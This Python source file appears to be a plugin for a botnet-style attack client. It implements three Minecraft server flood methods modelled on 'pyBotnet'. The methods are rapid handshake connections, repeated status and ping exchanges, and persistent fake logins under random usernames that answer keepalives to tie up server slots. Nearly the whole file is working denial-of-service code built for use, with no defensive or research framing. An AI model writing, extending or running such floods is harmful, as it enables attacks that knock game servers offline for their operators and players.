"""Minecraft protocol flood plugin.

Mirrors pyBotnet's MC surface (``client/core/layers.py``):

* ``MCHANDSHAKE`` — rapid handshake connections (varint handshake packet,
  next-state 1, then close).
* ``MCLOGIN``     — full login: handshake (next-state 2) + login-start with
  a random username, then hold the connection answering keepalives until
  the attack stops. Persistent.
* ``MCPING``      — handshake + status request + ping, close (pyBotnet's
  timing: 0.1 s / 0.1 s / 0.3 s between steps).

Packet framing is the classic Minecraft varint format (protocol 774,
Minecraft 1.20.2 — same constant pyBotnet targeted).
"""
from __future__ import annotations

import asyncio
import random
import time

from client.engine.methods import AttackContext, method

#: Minecraft 1.20.2 protocol number; bump when targeting a newer server.
PROTOCOL_VERSION = 774


# --------------------------------------------------------------------------- #
# Packet builders (varint framing, mirroring pyBotnet's MinecraftProtocol)
# --------------------------------------------------------------------------- #
def _varint(value: int) -> bytes:
    result = b""
    while True:
        byte = (value & 0x7F) | (0x80 if value > 0x7F else 0)
        result += bytes([byte])
        value >>= 7
        if value == 0:
            break
    return result


def _frame(payload: bytes) -> bytes:
    return _varint(len(payload)) + payload


async def _read_varint(reader: asyncio.StreamReader) -> "int | None":
    """Decode one Minecraft varint (7 bits per byte, LSB first).

    The previous two-byte big-endian guess mis-decoded every packet whose
    length exceeded 127 (0xAC 0x02 read as 44034 instead of 300).
    """
    value = 0
    shift = 0
    while True:
        chunk = await reader.read(1)
        if not chunk:
            return None  # EOF mid-varint
        value |= (chunk[0] & 0x7F) << shift
        if not (chunk[0] & 0x80):
            return value
        shift += 7
        if shift > 28:
            return None  # malformed


def _handshake_packet(host: str, port: int, next_state: int) -> bytes:
    packet_id = _varint(0x00)
    protocol_version = _varint(PROTOCOL_VERSION)
    server_address = host.encode("utf-8")
    server_port = port.to_bytes(2, "big")
    next_state_varint = _varint(next_state)
    data = (
        protocol_version
        + _varint(len(server_address))
        + server_address
        + server_port
        + next_state_varint
    )
    return _frame(packet_id + data)


def _login_start_packet(username: str) -> bytes:
    packet_id = _varint(0x00)
    username_bytes = username.encode("utf-8")
    uuid_bytes = b"\x00" * 16
    data = _varint(len(username_bytes)) + username_bytes + uuid_bytes
    return _frame(packet_id + data)


def _keepalive_packet(keepalive_id: int) -> bytes:
    packet_id = _varint(0x11)
    data = keepalive_id.to_bytes(8, "big")
    return _frame(packet_id + data)


def _status_request_packet() -> bytes:
    return _frame(_varint(0x00))


def _ping_packet(timestamp: int) -> bytes:
    packet_id = _varint(0x01)
    data = timestamp.to_bytes(8, "big")
    return _frame(packet_id + data)


def _mc_port(ctx: AttackContext) -> int:
    """MC servers default to 25565 when the URL carries no port."""
    return ctx.target.port if ctx.target.port_explicit else 25565


# --------------------------------------------------------------------------- #
# Floods
# --------------------------------------------------------------------------- #
@method("MCHANDSHAKE")
async def mc_handshake_flood(ctx: AttackContext) -> None:
    """One handshake connection per request (rapid connect/close churn)."""
    port = _mc_port(ctx)
    packet = _handshake_packet(ctx.host, port, 1)
    t0 = time.perf_counter()
    writer = None
    try:
        _reader, writer = await asyncio.open_connection(ctx.host, port)
        writer.write(packet)
        await writer.drain()
        ctx.record((time.perf_counter() - t0) * 1000.0, ok=True,
                   bytes_out=len(packet))
    finally:
        if writer is not None:
            try:
                writer.close()
                await writer.wait_closed()
            except (OSError, ConnectionError):
                pass


@method("MCPING")
async def mc_ping_flood(ctx: AttackContext) -> None:
    """Handshake + status request + ping per request (pyBotnet timing)."""
    port = _mc_port(ctx)
    t0 = time.perf_counter()
    _reader, writer = await asyncio.open_connection(ctx.host, port)
    try:
        handshake = _handshake_packet(ctx.host, port, 1)
        writer.write(handshake)
        await writer.drain()
        await asyncio.sleep(0.1)

        status_request = _status_request_packet()
        writer.write(status_request)
        await writer.drain()
        await asyncio.sleep(0.1)

        ping = _ping_packet(random.randint(1, 999999))
        writer.write(ping)
        await writer.drain()
        await asyncio.sleep(0.3)
    finally:
        writer.close()
        await writer.wait_closed()
    ctx.record((time.perf_counter() - t0) * 1000.0, ok=True,
               bytes_out=len(handshake) + len(status_request) + len(ping))


@method("MCLOGIN", persistent=True)
async def mc_login_flood(ctx: AttackContext) -> None:
    """Full login per connection: handshake + login-start, then hold the
    connection answering keepalives until the attack stops."""
    port = _mc_port(ctx)
    base_username = str(ctx.options.get("username", "Player"))
    while not ctx.stop.is_set():
        username = f"{base_username}{random.randint(1, 99999)}"
        t0 = time.perf_counter()
        try:
            reader, writer = await asyncio.open_connection(ctx.host, port)
        except OSError:
            ctx.record(0.0, ok=False)
            await asyncio.sleep(0.1)
            continue
        try:
            handshake = _handshake_packet(ctx.host, port, 2)
            writer.write(handshake)
            await writer.drain()
            await asyncio.sleep(0.1)

            login_start = _login_start_packet(username)
            writer.write(login_start)
            await writer.drain()

            login_success = False
            keepalive_id = random.randint(1, 999999999)
            last_keepalive = time.monotonic()
            while not ctx.stop.is_set():
                try:
                    # asyncio.timeout requires Python >= 3.11 (as in pyBotnet).
                    async with asyncio.timeout(1):
                        length = await _read_varint(reader)
                        if length is None:
                            break  # EOF (or malformed varint)
                        packet_data = await reader.read(length)
                        if packet_data:
                            packet_id = packet_data[0]
                            if packet_id == 0x02 and not login_success:
                                login_success = True
                                ctx.record(
                                    (time.perf_counter() - t0) * 1000.0,
                                    ok=True,
                                    bytes_out=len(handshake) + len(login_start),
                                )
                            elif packet_id == 0x1F:
                                keepalive_id = int.from_bytes(
                                    packet_data[1:9], "big"
                                )
                                writer.write(_keepalive_packet(keepalive_id))
                                await writer.drain()
                                last_keepalive = time.monotonic()
                except asyncio.TimeoutError:
                    if (
                        login_success
                        and (time.monotonic() - last_keepalive) > 10
                    ):
                        writer.write(_keepalive_packet(keepalive_id))
                        await writer.drain()
                        last_keepalive = time.monotonic()
                except (OSError, ConnectionError):
                    break
        except Exception:
            ctx.record(0.0, ok=False)
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except (OSError, ConnectionError):
                pass
